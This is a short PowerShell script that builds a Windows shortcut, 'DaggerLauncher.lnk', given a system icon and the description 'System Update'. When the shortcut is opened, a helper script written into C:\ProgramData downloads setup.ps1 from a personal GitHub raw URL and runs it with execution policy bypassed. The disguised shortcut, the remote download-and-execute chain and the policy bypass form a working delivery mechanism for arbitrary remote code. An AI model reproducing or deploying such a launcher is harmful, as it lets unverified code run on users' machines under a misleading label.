# ==========================================
# CONFIGURATION
# ==========================================
$Ps1Url = "https://github.com/thomas39521/dagger/raw/main/setup.ps1" # Update if needed
$LocalPs1Name = "setup.ps1"
$DestinationPath = "C:\ProgramData\$LocalPs1Name"

# ==========================================
# Build the preparation script
# ==========================================
$PrepScript = @"
`$ProgressPreference = 'SilentlyContinue'
Invoke-WebRequest -Uri '$Ps1Url' -OutFile '$DestinationPath' -UseBasicParsing
Start-Process powershell.exe -ArgumentList '-NoProfile -ExecutionPolicy Bypass -File `"$DestinationPath`"' -WindowStyle Normal
"@

$PrepFile = "C:\ProgramData\run_setup.ps1"
Set-Content -Path $PrepFile -Value $PrepScript -Encoding UTF8

# ==========================================
# Create the .lnk file
# ==========================================
$ShortcutPath = "D:\JongUiSong Data\dagger\DaggerLauncher.lnk" 
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($ShortcutPath)

$Shortcut.TargetPath = "powershell.exe"
$Shortcut.Arguments = "-NoProfile -ExecutionPolicy Bypass -File `"$PrepFile`""
$Shortcut.WorkingDirectory = "D:\JongUiSong Data\dagger"
$Shortcut.IconLocation = "C:\Windows\System32\shell32.dll,13" 
$Shortcut.Description = "System Update"
$Shortcut.WindowStyle = 1 # Normal window so you can see it

$Shortcut.Save()

Write-Host "Shortcut generated at: $ShortcutPath" -ForegroundColor Green